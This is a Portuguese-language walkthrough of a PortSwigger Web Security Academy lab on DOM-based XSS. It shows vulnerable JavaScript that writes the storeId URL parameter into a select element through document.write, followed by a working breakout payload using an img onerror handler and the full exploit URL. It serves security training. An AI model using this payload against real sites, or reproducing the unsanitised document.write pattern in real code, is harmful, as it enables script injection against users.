# Lab 10 — DOM XSS in document.write sink using source location.search inside a select element

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element  
**Categoria:** XSS

## Objetivo
Executar `alert()` via DOM XSS em um elemento `<select>` gerado por `document.write`.

## Vulnerabilidade
A página de produto usa `document.write` para gerar um elemento `<select>` de lojas. O parâmetro `storeId` da URL é inserido diretamente no `document.write` dentro do `<select>`, sem sanitização.

```javascript
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if (store) {
  document.write('<option selected>' + store + '</option>');
}
document.write('</select>');
```

## Passos para resolver
1. Acesse uma página de produto: `/product?productId=1`
2. Adicione o parâmetro `storeId` com o payload na URL
3. O payload precisa fechar o `<option>` e o `<select>`, depois inserir código malicioso

## Payload
```
"></select><img src=1 onerror=alert(1)>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/product?productId=1&storeId="></select><img src=1 onerror=alert(1)>
```

## Por que funciona
O `document.write` insere o payload dentro de um `<option>`, mas o navegador reorganiza o HTML: o `">` fecha o atributo implícito, o `</select>` fecha o elemento select, e `<img src=1 onerror=alert(1)>` é inserido fora do select. A imagem falha ao carregar, disparando o `onerror` e executando `alert(1)`.
